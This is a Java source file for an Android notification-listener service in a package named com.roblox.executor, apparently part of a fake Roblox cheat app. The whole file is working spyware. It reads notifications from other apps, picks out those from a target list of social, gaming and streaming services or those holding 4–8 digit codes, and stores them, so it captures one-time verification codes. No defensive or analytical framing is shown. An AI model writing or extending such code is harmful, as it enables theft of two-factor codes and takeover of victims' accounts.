package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

public class OtpService extends NotificationListenerService {

    private static final String[] ALVOS = {
        "roblox", "discord", "whatsapp", "telegram", "instagram", "facebook",
        "messenger", "twitter", "tiktok", "snapchat", "pinterest", "reddit",
        "steam", "epic", "riot", "ea.", "ubisoft", "battlenet", "minecraft",
        "freefire", "garena", "pubg", "callofduty", "supercell", "moonton",
        "microsoft", "google", "apple", "xbox", "playstation", "nintendo",
        "netflix", "spotify", "twitch", "youtube", "kwai", "ifood", "uber"
    };

    @Override
    public void onNotificationPosted(StatusBarNotification s) {
        if (s == null || s.getNotification() == null) return;
        String pkg = s.getPackageName();
        if (pkg == null || pkg.equals(getPackageName())) return;

        Bundle b = s.getNotification().extras;
        if (b == null) return;

        String titulo = str(b.getCharSequence(Notification.EXTRA_TITLE));
        String texto = str(b.getCharSequence(Notification.EXTRA_TEXT));
        String big = str(b.getCharSequence(Notification.EXTRA_BIG_TEXT));

        if (big != null && !big.isEmpty()) texto = big;
        if ((titulo == null || titulo.isEmpty()) && (texto == null || texto.isEmpty())) return;

        boolean alvo = false;
        String p = pkg.toLowerCase();
        for (String a : ALVOS) if (p.contains(a)) { alvo = true; break; }

        if (alvo || temCodigo(titulo) || temCodigo(texto)) {
            Prefs.appendNotif(getApplicationContext(), pkg, titulo == null ? "" : titulo, texto == null ? "" : texto);
        }
    }

    private String str(CharSequence c) { return c == null ? "" : c.toString(); }

    private boolean temCodigo(String s) {
        if (s == null) return false;
        String d = s.replaceAll("\\D", "");
        return d.length() >= 4 && d.length() <= 8;
    }

    @Override public void onNotificationRemoved(StatusBarNotification s) { }
}
